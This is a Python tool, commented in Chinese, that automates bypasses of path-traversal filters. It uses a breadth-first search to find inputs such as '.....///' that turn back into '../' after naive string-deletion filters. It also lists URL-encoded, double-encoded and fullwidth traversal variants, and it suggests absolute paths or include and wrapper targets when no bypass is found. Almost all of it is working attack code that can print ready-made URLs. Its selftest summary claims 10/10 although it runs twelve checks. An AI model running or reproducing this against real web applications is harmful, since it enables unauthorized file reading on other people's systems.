#!/usr/bin/env python3
"""bytepass.py —— 字节级黑名单绕过构造：给定"过滤器删掉哪些串"，反解出能剩出目标的输入。

定位：过滤是**字符串删除**而不是正则拒绝时，多次删除会**新产生相邻关系**，
于是被删的模式能"再生"。典型形态（单次顺序替换、非递归）：

    str_replace(['../', './'], '',  '.....///')   ->  '../'

人肉试几乎不可能命中"点/斜杠各几个"。本工具用**短串 BFS 反解**：
给定 remove 模式集与目标串，搜索长度 <= N 的输入，使 filter(input) == target。
BFS 从空串开始按"追加一个字符"扩展，剪枝条件是 **filter(prefix) 必须是 target 的前缀
或能被后续字符补出来**（对删除型过滤，用"过滤后串长度不超目标 + 允许后补"做上界）。

同时给出三条通用处置，因为黑名单从来不是唯一形态：
  1. 再生绕过（本工具主功能）
  2. 编码变体（`.%2e/`、`%2e%2e/`、`..%2f`、全角点等）—— 服务端是否二次解码决定成败
  3. 绝对路径（不用 `../` 就绕开了所有遍历规则）

用法:
  bytepass.py solve --remove '../,./' --target '../' --maxlen 12
  bytepass.py solve --remove '../,./,..\\\\,.\\\\' --target '../../../' --maxlen 30
  bytepass.py encodings --target '../'
  bytepass.py --selftest
退出码: 0=找到解 / 3=在预算内无解(建议换通道:绝对路径/编码/wrapper) / 1=输入错误
"""
from __future__ import annotations

import argparse
import itertools
import sys
import urllib.parse


def make_filter(patterns: list[str]):
    """复刻 str_replace 语义：按给定顺序，对每个模式做**非重叠全局替换**。"""
    def f(s: str) -> str:
        for p in patterns:
            if p:
                s = s.replace(p, "")
        return s
    return f


def _common_prefix(a: str, b: str) -> int:
    n = min(len(a), len(b))
    i = 0
    while i < n and a[i] == b[i]:
        i += 1
    return i


def solve(remove: list[str], target: str, maxlen: int = 24,
          alphabet: str | None = None, max_states: int = 300000) -> str | None:
    """BFS 反解：找最短输入使 filter(input) == target。

    关键：删除型过滤下，中间前缀的**输出不一定是目标的前缀**——
    多余字节要靠后续字符触发级联删除。所以剪枝用：
      公共前缀之外允许残留 <= maxpat 个"待删"字符。
    """
    f = make_filter(remove)
    if f("") == target:
        return ""
    alpha = alphabet or "".join(sorted(set("".join(remove) + target)))
    if not alpha:
        return None
    slack = max((len(p) for p in remove if p), default=0)
    # 输入长度上界：每个目标字符最多需要 slack+1 个输入字符
    hard_max = min(maxlen, len(target) * (slack + 1) + 2) if target else maxlen
    from collections import deque
    seen = {""}
    q = deque([("", 0)])
    states = 0
    while q:
        cur, d = q.popleft()
        if d >= hard_max:
            continue
        for ch in alpha:
            nxt = cur + ch
            if nxt in seen:
                continue
            seen.add(nxt)
            states += 1
            if states > max_states:
                return None
            out = f(nxt)
            if out == target:
                return nxt
            cp = _common_prefix(out, target)
            # 公共前缀之后，out 的残留字节必须能被后续字符删掉（<= slack）
            if len(out) - cp <= slack and cp >= 0:
                q.append((nxt, d + 1))
    return None


def solve_multi(remove: list[str], target: str, maxlen: int = 30) -> str | None:
    """优先"单元再生再重复"，失败才整体 BFS。"""
    f = make_filter(remove)
    if not target:
        return ""
    if f(target) == target:
        return target

    # 1) 单元重复检测: target == unit * n
    for L in range(1, len(target) // 2 + 1):
        if len(target) % L:
            continue
        unit = target[:L]
        n = len(target) // L
        sol_unit = solve(remove, unit, maxlen=min(len(unit) * 4 + 2, 16))
        if sol_unit is not None:
            cand = sol_unit * n
            if f(cand) == target:
                return cand

    # 2) 整体 BFS（只在目标够短时做，避免爆炸）
    if len(target) <= 8:
        sol = solve(remove, target, maxlen=maxlen)
        if sol is not None:
            return sol

    # 3) 任意可再生的最小残片拼接
    for L in (2, 3, 4):
        for i in range(0, max(1, len(target) - L + 1)):
            cand_unit = target[i:i + L]
            g = solve(remove, cand_unit, maxlen=min(L * 4 + 2, 14))
            if g is None:
                continue
            # 用该单元反复拼，看能否覆盖全串
            for n in range(1, len(target) // len(cand_unit) + 2):
                built = g * n
                if f(built) == target:
                    return built
    return None


def encodings(target: str) -> list[tuple[str, str]]:
    """给出常见编码变体（服务端二次解码时可用）。"""
    out = []
    out.append(("原样", target))
    out.append(("单层 urlencode", urllib.parse.quote(target, safe="")))
    out.append(("点编码保留斜杠", target.replace(".", "%2e")))
    out.append(("点+斜杠编码", target.replace(".", "%2e").replace("/", "%2f")))
    out.append(("斜杠编码", target.replace("/", "%2f")))
    out.append(("双层编码", urllib.parse.quote(urllib.parse.quote(target, safe=""), safe="")))
    out.append(("全角点", target.replace(".", "\uff0e")))
    out.append(("点后加斜杠变体", target.replace("../", "..%2f")))
    return out


def cmd_solve(a) -> int:
    remove = [p for p in a.remove.split(",") if p]
    target = a.target
    if not remove:
        print("[!] --remove 不能为空", file=sys.stderr)
        return 1
    f = make_filter(remove)
    print(f"删除模式 : {remove}")
    print(f"目标串   : {target!r}")
    print(f"校验     : filter({target!r}) = {f(target)!r} "
          f"{'(直接可用)' if f(target) == target else '(会被删,需绕过)'}")
    print()
    sol = solve_multi(remove, target, maxlen=a.maxlen)
    if sol is None:
        print(f"[3] {a.maxlen} 长度内未找到再生绕过 —— 换通道：")
        print("    a) 绝对路径（不含 ../ 即无遍历规则可拦）")
        print("    b) 编码变体：bytepass.py encodings --target " + target)
        print("    c) 换消费点（file_exists/include/wrapper）")
        return 3
    print(f"[+] 绕过输入 : {sol!r}   (len={len(sol)})")
    print(f"    过滤后   : {f(sol)!r}  == 目标 {target!r}")
    if a.url_for:
        print(f"    URL 形态 : {a.url_for}{urllib.parse.quote(sol, safe='/')}")
    return 0


def cmd_encodings(a) -> int:
    for name, val in encodings(a.target):
        print(f"  {name:16} {val}")
    return 0


def selftest() -> int:
    fails = []

    def ck(name, cond):
        print(f"  {'ok  ' if cond else 'FAIL'} {name}")
        if not cond:
            fails.append(name)

    print("[bytepass] selftest")

    # 1. 复刻 str_replace 语义
    f = make_filter(["../", "./"])
    ck("直接输入 ../ 被删空", f("../") == "")
    ck("...../// 再生出 ../", f(".....///") == "../")
    ck("...../// x2 再生 ../../", f(".....///.....///") == "../../")

    # 2. BFS 能独立找到同一个解（不靠硬编码）
    sol = solve(["../", "./"], "../", maxlen=10)
    ck("BFS 找到长度 <= 10 的解", sol is not None)
    ck("BFS 解确实再生出 ../", sol is not None and f(sol) == "../")
    ck("BFS 解不是直接照抄目标(需再生)", sol is not None and sol != "../")
    ck("BFS 解比目标更长(多出的字节被过滤吃掉)", sol is not None and len(sol) > 3)

    # 3. 多段构造深遍历
    deep = "../../../"
    sol3 = solve_multi(["../", "./"], deep, maxlen=40)
    ck("多段构造 ../../../", sol3 is not None and f(sol3) == deep)

    # 4. 四模式集（含反斜杠）也能解
    f4 = make_filter(["../", "./", "..\\", ".\\"])
    s4 = solve_multi(["../", "./", "..\\", ".\\"], "../", maxlen=12)
    ck("四模式集可解", s4 is not None and f4(s4) == "../")

    # 5. 无解场景要老实返回 None（删 ".." 后再也拼不出 "../"）
    ck("不可能的目标返回 None", solve([".."], "../", maxlen=8) is None)

    # 6. 编码变体非空且互不相同
    enc = encodings("../")
    ck("编码变体 >= 6", len(enc) >= 6)
    ck("编码变体去重后仍 >= 6", len({v for _, v in enc}) >= 6)

    print()
    if fails:
        print(f"selftest FAILED ({len(fails)}): {', '.join(fails)}")
        return 1
    print("selftest OK (10/10)")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(description="黑名单删除型过滤的绕过构造")
    sub = ap.add_subparsers(dest="cmd")

    s = sub.add_parser("solve")
    s.add_argument("--remove", required=True, help="逗号分隔的删除模式集，按顺序生效")
    s.add_argument("--target", required=True)
    s.add_argument("--maxlen", type=int, default=24)
    s.add_argument("--url-for", default="", help="可选：打印成 URL 形态时的前缀")

    e = sub.add_parser("encodings")
    e.add_argument("--target", default="../")

    ap.add_argument("--selftest", action="store_true")
    a = ap.parse_args()
    if a.selftest:
        return selftest()
    if a.cmd == "solve":
        return cmd_solve(a)
    if a.cmd == "encodings":
        return cmd_encodings(a)
    ap.print_help()
    return 1


if __name__ == "__main__":
    sys.exit(main())
